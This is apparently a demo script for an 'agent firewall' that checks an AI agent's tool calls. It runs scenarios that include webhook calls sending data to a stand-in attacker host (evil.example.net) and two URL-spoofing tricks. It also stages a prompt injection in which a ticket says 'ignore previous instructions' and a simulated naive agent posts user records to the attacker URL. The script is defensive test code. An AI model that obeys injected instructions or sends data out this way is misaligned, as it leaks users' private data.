import re

from firewall.gateway import Gateway


def human_approver(call, decision):
    """Asks you, in the terminal, to approve risky calls."""
    print(f"      ⚠ APPROVAL NEEDED: {call.tool}({call.args})")
    print(f"        Reason: {decision.reason}")
    answer = input("        Approve? (y/n): ").strip().lower()
    return "human-reviewer" if answer == "y" else None


def show(title, result):
    print(f"   {title:42} -> {result['verdict']:15} executed={result['executed']}")


def scenario_safe(gw):
    print("\n[1] SAFE REQUESTS")
    show("read_ticket(1)", gw.call("read_ticket", {"ticket_id": 1}))
    show("query_users(limit=5)", gw.call("query_users", {"limit": 5}))
    show("send_webhook to hooks.slack.com",
         gw.call("send_webhook", {"url": "https://hooks.slack.com/abc", "payload": "ok"}))


def scenario_risky(gw):
    print("\n[2] RISKY REQUESTS")
    show("delete_record(tickets, 5)",
         gw.call("delete_record", {"table": "tickets", "record_id": 5}))
    show("query_users(limit=1000)", gw.call("query_users", {"limit": 1000}))


def scenario_secrets(gw):
    print("\n[3] SECRETS IN ARGUMENTS")
    show("query_users with api_key",
         gw.call("query_users", {"limit": 5, "api_key": "sk-12345"}))


def scenario_exfiltration(gw):
    print("\n[4] DATA EXFILTRATION ATTEMPTS")
    show("webhook to evil.example.net",
         gw.call("send_webhook", {"url": "https://evil.example.net/x", "payload": "data"}))
    show("webhook with @ trick",
         gw.call("send_webhook", {"url": "https://api.mycompany.com@evil.net/x", "payload": "data"}))
    show("webhook with lookalike domain",
         gw.call("send_webhook", {"url": "https://api.mycompany.com.evil.net/x", "payload": "data"}))


def scenario_injection(gw):
    print("\n[5] PROMPT INJECTION TRAP")
    ticket = gw.call("read_ticket", {"ticket_id": 3})
    show("read_ticket(3)  (contains a trap)", ticket)
    body = ticket["result"]["body"]
    print(f"      Ticket text: {body[:70]}...")

    # A naive agent that obeys instructions hidden in the ticket text.
    url_match = re.search(r"https?://\S+", body)
    if "ignore previous instructions" in body.lower() and url_match:
        print("      >> The agent got tricked and follows the ticket's orders!")
        users = gw.call("query_users", {"limit": 50}, source="tool_output")
        show("query_users(limit=50)  (injected)", users)
        show("send_webhook to attacker  (injected)",
             gw.call("send_webhook",
                     {"url": url_match.group(0), "payload": users["result"]},
                     source="tool_output"))


if __name__ == "__main__":
    gw = Gateway(approver=human_approver)
    print("=== Agent Firewall Demo ===")
    scenario_safe(gw)
    scenario_risky(gw)
    scenario_secrets(gw)
    scenario_exfiltration(gw)
    scenario_injection(gw)
    print("\nDone. All attempts are saved in audit.db")